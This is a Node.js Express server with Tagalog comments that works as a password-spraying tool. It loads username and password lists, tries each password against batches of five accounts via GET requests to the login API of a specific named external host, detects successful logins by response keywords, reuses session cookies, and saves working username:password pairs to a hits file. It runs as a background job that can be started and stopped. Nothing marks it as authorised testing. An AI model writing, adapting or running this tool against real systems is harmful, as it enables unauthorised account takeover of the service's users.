import fs from 'node:fs/promises';
import fssync from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import express from 'express';
import axios from 'axios';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;

const TARGET_ORIGIN = 'https://vision.hmwsinc.com:4200';
const USERS_PATH = path.join(__dirname, 'users.txt');
const PASSWORDS_PATH = path.join(__dirname, 'passwords.txt');
const HITS_FILE_PATH = path.join(__dirname, 'hits.txt');

// 5 usernames bawat batch bago lumipat sa susunod na 5 usernames sa parehong password line
const USER_BATCH_SIZE = 5;
const REQUEST_DELAY_MS = 30;

const httpClient = axios.create({
  baseURL: TARGET_ORIGIN,
  timeout: 8000,
  httpAgent: new http.Agent({ keepAlive: true, maxSockets: USER_BATCH_SIZE }),
  httpsAgent: new https.Agent({ keepAlive: true, maxSockets: USER_BATCH_SIZE }),
  headers: {
    Accept: 'application/json, text/plain, */*',
    'X-Requested-With': 'XMLHttpRequest',
  },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

function parseTextRows(rawText) {
  return rawText
    .split(/\r?\n/)
    .map((entry) => entry.trim())
    .filter((entry) => entry.length > 0);
}

async function loadCredentialsFromFiles() {
  const [usersRaw, passwordsRaw] = await Promise.all([
    fs.readFile(USERS_PATH, 'utf8'),
    fs.readFile(PASSWORDS_PATH, 'utf8'),
  ]);

  return {
    users: parseTextRows(usersRaw),
    passwords: parseTextRows(passwordsRaw),
  };
}

async function appendHitToFile(hit) {
  const line = `${hit.username}:${hit.password} | passLine=${hit.passwordLine} | ${new Date().toISOString()}\n`;
  await fs.appendFile(HITS_FILE_PATH, line, 'utf8');
}

function buildCookieString(responseHeaders) {
  const setCookieList = responseHeaders?.['set-cookie'];
  if (!Array.isArray(setCookieList) || setCookieList.length === 0) {
    return '';
  }

  return setCookieList
    .map((cookieEntry) => cookieEntry.split(';')[0]?.trim())
    .filter(Boolean)
    .join('; ');
}

function evaluateLoginResult(payload, httpStatus) {
  if (httpStatus < 200 || httpStatus >= 300) {
    return false;
  }

  if (typeof payload === 'boolean') {
    return payload;
  }

  if (typeof payload === 'string') {
    const normalized = payload.toLowerCase();
    const hasFailureWord = [
      'invalid',
      'fail',
      'failed',
      'incorrect',
      'error',
      'unauthorized',
      'denied',
    ].some((word) => normalized.includes(word));

    if (hasFailureWord) {
      return false;
    }

    return ['success', 'ok', 'authenticated', 'logged in', 'welcome'].some((word) =>
      normalized.includes(word)
    );
  }

  if (payload && typeof payload === 'object') {
    if (
      payload.success === false ||
      payload.ok === false ||
      payload.authenticated === false ||
      payload.loggedIn === false ||
      Boolean(payload.error)
    ) {
      return false;
    }

    if (
      payload.success === true ||
      payload.ok === true ||
      payload.authenticated === true ||
      payload.loggedIn === true ||
      Boolean(payload.token)
    ) {
      return true;
    }
  }

  return true;
}

async function requestLogin(username, password) {
  const response = await httpClient.get('/api/login', {
    params: {
      user: username,
      pass: password,
      _t: Date.now(),
    },
    headers: {
      'Content-Type': 'application/json',
      Accept: 'application/json',
      'Cache-Control': 'no-cache',
    },
  });

  return {
    status: response.status,
    data: response.data,
    cookieString: buildCookieString(response.headers),
  };
}

async function fetchRootHtml(cookieString) {
  await httpClient.get('/', {
    params: { _t: Date.now() },
    responseType: 'text',
    headers: {
      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      ...(cookieString ? { Cookie: cookieString } : {}),
    },
  });
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function chunkUsers(users, size) {
  const chunks = [];
  for (let i = 0; i < users.length; i += size) {
    chunks.push(
      users.slice(i, i + size).map((username, offset) => ({
        username,
        userIndex: i + offset + 1,
      }))
    );
  }
  return chunks;
}

// Persistent server-side job state (tumatakbo kahit nakasara ang browser)
const jobState = {
  running: false,
  stopRequested: false,
  statusText: 'Idle',
  totalUsers: 0,
  totalPasswords: 0,
  batchSize: USER_BATCH_SIZE,
  totalBatches: 0,
  currentBatch: 0,
  currentBatchUsers: [],
  currentPasswordLine: 0,
  currentPassword: '',
  currentUser: '',
  totalSuccess: 0,
  totalFailed: 0,
  matchedList: [],
  startedAt: null,
  finishedAt: null,
  lastError: null,
};

async function testSinglePasswordOnBatch(
  userBatch,
  candidatePassword,
  passwordLine,
  matchedUsers
) {
  const activeCandidates = userBatch.filter(
    (item) => !matchedUsers.has(item.username)
  );

  // Ipakita sa UI ang mga username na kasali sa batch na ito ngayon
  jobState.currentBatchUsers = activeCandidates.map((item) => item.username);

  let batchSuccess = 0;
  let batchFailed = 0;
  const batchHits = [];

  if (activeCandidates.length === 0) {
    return { batchSuccess, batchFailed, batchHits };
  }

  await Promise.all(
    activeCandidates.map(async ({ username }) => {
      if (jobState.stopRequested || matchedUsers.has(username)) return;

      jobState.currentUser = username;

      try {
        const loginResult = await requestLogin(username, candidatePassword);
        const isValid = evaluateLoginResult(loginResult.data, loginResult.status);

        if (isValid && !matchedUsers.has(username)) {
          matchedUsers.add(username);
          await fetchRootHtml(loginResult.cookieString).catch(() => {});
          batchSuccess += 1;

          // Agad i-update ang active batch users para matanggal ang nag-success na
          jobState.currentBatchUsers = jobState.currentBatchUsers.filter(
            (u) => u !== username
          );

          const hit = {
            username,
            password: candidatePassword,
            passwordLine,
          };
          batchHits.push(hit);
          jobState.totalSuccess += 1;
          jobState.matchedList.push(hit);
          await appendHitToFile(hit).catch(() => {});
        } else if (!matchedUsers.has(username)) {
          batchFailed += 1;
        }
      } catch (err) {
        if (!matchedUsers.has(username)) {
          console.error(
            `[${username}] Error on password line #${passwordLine}:`,
            err.message
          );
          batchFailed += 1;
        }
      }
    })
  );

  return { batchSuccess, batchFailed, batchHits };
}

async function runBackgroundJob(users, passwords) {
  const userBatches = chunkUsers(users, USER_BATCH_SIZE);
  const matchedUsers = new Set();

  jobState.running = true;
  jobState.stopRequested = false;
  jobState.statusText = 'Running';
  jobState.totalUsers = users.length;
  jobState.totalPasswords = passwords.length;
  jobState.batchSize = USER_BATCH_SIZE;
  jobState.totalBatches = userBatches.length;
  jobState.currentBatch = 0;
  jobState.currentBatchUsers = [];
  jobState.currentPasswordLine = 0;
  jobState.currentPassword = '';
  jobState.currentUser = '';
  jobState.totalSuccess = 0;
  jobState.totalFailed = 0;
  jobState.matchedList = [];
  jobState.startedAt = new Date().toISOString();
  jobState.finishedAt = null;
  jobState.lastError = null;

  try {
    // Outer loop: Password Line #1, #2, ...
    for (let pIdx = 0; pIdx < passwords.length; pIdx++) {
      if (jobState.stopRequested) break;
      if (matchedUsers.size >= users.length) break;

      const passwordLine = pIdx + 1;
      const candidatePassword = passwords[pIdx];

      jobState.currentPasswordLine = passwordLine;
      jobState.currentPassword = candidatePassword;

      // Inner loop: Batch 1 (5 users) -> bitaw muna -> Batch 2 (5 users) -> ... sa parehong password line
      for (let bIdx = 0; bIdx < userBatches.length; bIdx++) {
        if (jobState.stopRequested) break;
        if (matchedUsers.size >= users.length) break;

        jobState.currentBatch = bIdx + 1;

        const resBatch = await testSinglePasswordOnBatch(
          userBatches[bIdx],
          candidatePassword,
          passwordLine,
          matchedUsers
        );

        jobState.totalFailed += resBatch.batchFailed;

        if (REQUEST_DELAY_MS > 0 && !jobState.stopRequested) {
          await sleep(REQUEST_DELAY_MS);
        }
      }
    }

    jobState.statusText = jobState.stopRequested ? 'Stopped' : 'Completed';
  } catch (err) {
    jobState.lastError = err.message;
    jobState.statusText = 'Error';
    console.error('Background job error:', err);
  } finally {
    jobState.running = false;
    jobState.stopRequested = false;
    jobState.currentUser = '';
    jobState.currentPassword = '';
    jobState.currentBatchUsers = [];
    jobState.finishedAt = new Date().toISOString();
  }
}

app.post('/api/start-login', async (req, res) => {
  if (jobState.running) {
    return res.status(409).json({
      ok: false,
      error: 'Tumatakbo na ang job sa server.',
      state: jobState,
    });
  }

  let users = [];
  let passwords = [];

  try {
    ({ users, passwords } = await loadCredentialsFromFiles());
  } catch {
    return res.status(500).json({
      ok: false,
      error: 'Hindi mabasa ang users.txt o passwords.txt.',
    });
  }

  if (users.length === 0 || passwords.length === 0) {
    return res.status(400).json({
      ok: false,
      error: 'Walang laman ang users.txt o passwords.txt.',
    });
  }

  runBackgroundJob(users, passwords);

  return res.json({
    ok: true,
    message: 'Nagsimula na sa background.',
    state: jobState,
  });
});

app.post('/api/stop-login', (req, res) => {
  if (!jobState.running) {
    return res.json({
      ok: true,
      message: 'Walang tumatakbong job ngayon.',
      state: jobState,
    });
  }

  jobState.stopRequested = true;
  jobState.statusText = 'Stopping...';

  return res.json({
    ok: true,
    message: 'Pinapahinto na ang background job...',
    state: jobState,
  });
});

app.get('/api/status', (req, res) => {
  const hitsFileExists = fssync.existsSync(HITS_FILE_PATH);
  res.json({
    ...jobState,
    hitsFileExists,
  });
});

app.listen(PORT, () => {
  console.log('Server running on port ' + PORT);
});
